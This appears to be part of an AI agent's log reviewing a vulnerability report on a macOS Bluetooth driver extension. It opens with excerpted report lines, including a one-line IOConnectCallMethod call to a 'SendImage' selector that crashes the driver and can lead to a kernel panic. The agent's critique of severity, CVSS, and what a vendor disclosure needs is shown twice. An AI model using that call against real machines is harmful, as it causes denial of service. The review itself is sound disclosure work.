155:IOConnectCallMethod(conn, 7 /*SendImage*/, NULL, 0, any_data, any_size, NULL, NULL, NULL, NULL);
157:- `__assert_rtn` at SendImage+1064 → `.cold.4` → `abort()`
163:- Same NULL dereference in the shared `hci_ipc_send_frame` code path
181:The `allow-any-userclient-access` entitlement on AppleSunriseBluetooth tells IOKit to skip
187:3. Call any selector via `IOConnectCallMethod`
205:  - NO `allow-any-userclient-access`
218:| allow-any-userclient-access | **YES** | NO |
227:| Firmware upload | SendImage (no validation) | sendImage (gated) |
233:Both WiFi and BT DEXTs on the Neo have `allow-any-userclient-access=true`, but WiFi is
238:| allow-any-userclient-access | YES | YES |
codex
1. The `HIGH` rating is overstated as written. I would rate it `MEDIUM` unless you can prove a deterministic, entitlement-free repro from a sandboxed app. The current impact is local availability only: forced reboot / kernel panic, no demonstrated code execution, privilege escalation, data access, or integrity impact. The CVSS given is also wrong: `AV:L/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` is not 7.5; it is a medium-severity local DoS class issue. If you later show reliable App Sandbox reachability plus persistent reboot-on-login behavior, Apple may still prioritize it highly operationally, but the security class remains local DoS.

2. The PoC is not yet sufficient for an Apple report. What’s missing is the one thing Apple will need most: a single, deterministic reproducer. Right now the finding mixes “autonomous probing caused crashes” with later claims of exact root causes. For vendor filing, include:
   - One standalone PoC per bug, with exact service name, selector, scalar/struct inputs, sizes, and expected return/crash behavior.
   - A clean end-to-end repro from fresh boot to panic, including how many iterations and timing.
   - Proof that `IOServiceOpen` and `IOConnectCallMethod` succeed from an unentitled process, and separately from a sandboxed process if you want to claim sandbox reachability.
   - Preconditions: Bluetooth state, hardware requirement, whether pairing/radio enablement matters.
   - Full panic + crash logs and the exact OS build.

3. Missing analysis:
   - Clear separation of issues: this is at least one driver crash bug plus a crash-threshold-to-panic consequence. Do not blur them into one root cause.
   - Confidence level for each claimed vector. `SendImage` looks evidenced; the HCI/ACL/SCO/ISO paths need equally concrete proof.
   - Reachability analysis: which user clients/services are actually exposed, and whether all selectors are callable by unprivileged clients.
   - Root-cause depth: what assertion fails, what state/precondition is violated, and whether the NULL deref is directly user-controlled.
   - Affected scope: other models/builds, and whether this is specific to MT7932 hardware presence or merely DEXT installation.

4. I would report it to Apple, but only after tightening it. An unprivileged, repeatable kernel panic is reportable. I would file it as: “AppleSunriseBluetooth local DoS via unprivileged UserClient methods causing repeated DEXT crashes and eventual IOUserServer panic.” I would not lead with “HIGH,” “boot loop,” or broader architectural claims unless you have direct repro evidence for those. The strongest report is one precise bug, one precise PoC, one precise impact statement.
tokens used
22,505
1. The `HIGH` rating is overstated as written. I would rate it `MEDIUM` unless you can prove a deterministic, entitlement-free repro from a sandboxed app. The current impact is local availability only: forced reboot / kernel panic, no demonstrated code execution, privilege escalation, data access, or integrity impact. The CVSS given is also wrong: `AV:L/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` is not 7.5; it is a medium-severity local DoS class issue. If you later show reliable App Sandbox reachability plus persistent reboot-on-login behavior, Apple may still prioritize it highly operationally, but the security class remains local DoS.

2. The PoC is not yet sufficient for an Apple report. What’s missing is the one thing Apple will need most: a single, deterministic reproducer. Right now the finding mixes “autonomous probing caused crashes” with later claims of exact root causes. For vendor filing, include:
   - One standalone PoC per bug, with exact service name, selector, scalar/struct inputs, sizes, and expected return/crash behavior.
   - A clean end-to-end repro from fresh boot to panic, including how many iterations and timing.
   - Proof that `IOServiceOpen` and `IOConnectCallMethod` succeed from an unentitled process, and separately from a sandboxed process if you want to claim sandbox reachability.
   - Preconditions: Bluetooth state, hardware requirement, whether pairing/radio enablement matters.
   - Full panic + crash logs and the exact OS build.

3. Missing analysis:
   - Clear separation of issues: this is at least one driver crash bug plus a crash-threshold-to-panic consequence. Do not blur them into one root cause.
   - Confidence level for each claimed vector. `SendImage` looks evidenced; the HCI/ACL/SCO/ISO paths need equally concrete proof.
   - Reachability analysis: which user clients/services are actually exposed, and whether all selectors are callable by unprivileged clients.
   - Root-cause depth: what assertion fails, what state/precondition is violated, and whether the NULL deref is directly user-controlled.
   - Affected scope: other models/builds, and whether this is specific to MT7932 hardware presence or merely DEXT installation.

4. I would report it to Apple, but only after tightening it. An unprivileged, repeatable kernel panic is reportable. I would file it as: “AppleSunriseBluetooth local DoS via unprivileged UserClient methods causing repeated DEXT crashes and eventual IOUserServer panic.” I would not lead with “HIGH,” “boot loop,” or broader architectural claims unless you have direct repro evidence for those. The strongest report is one precise bug, one precise PoC, one precise impact statement.
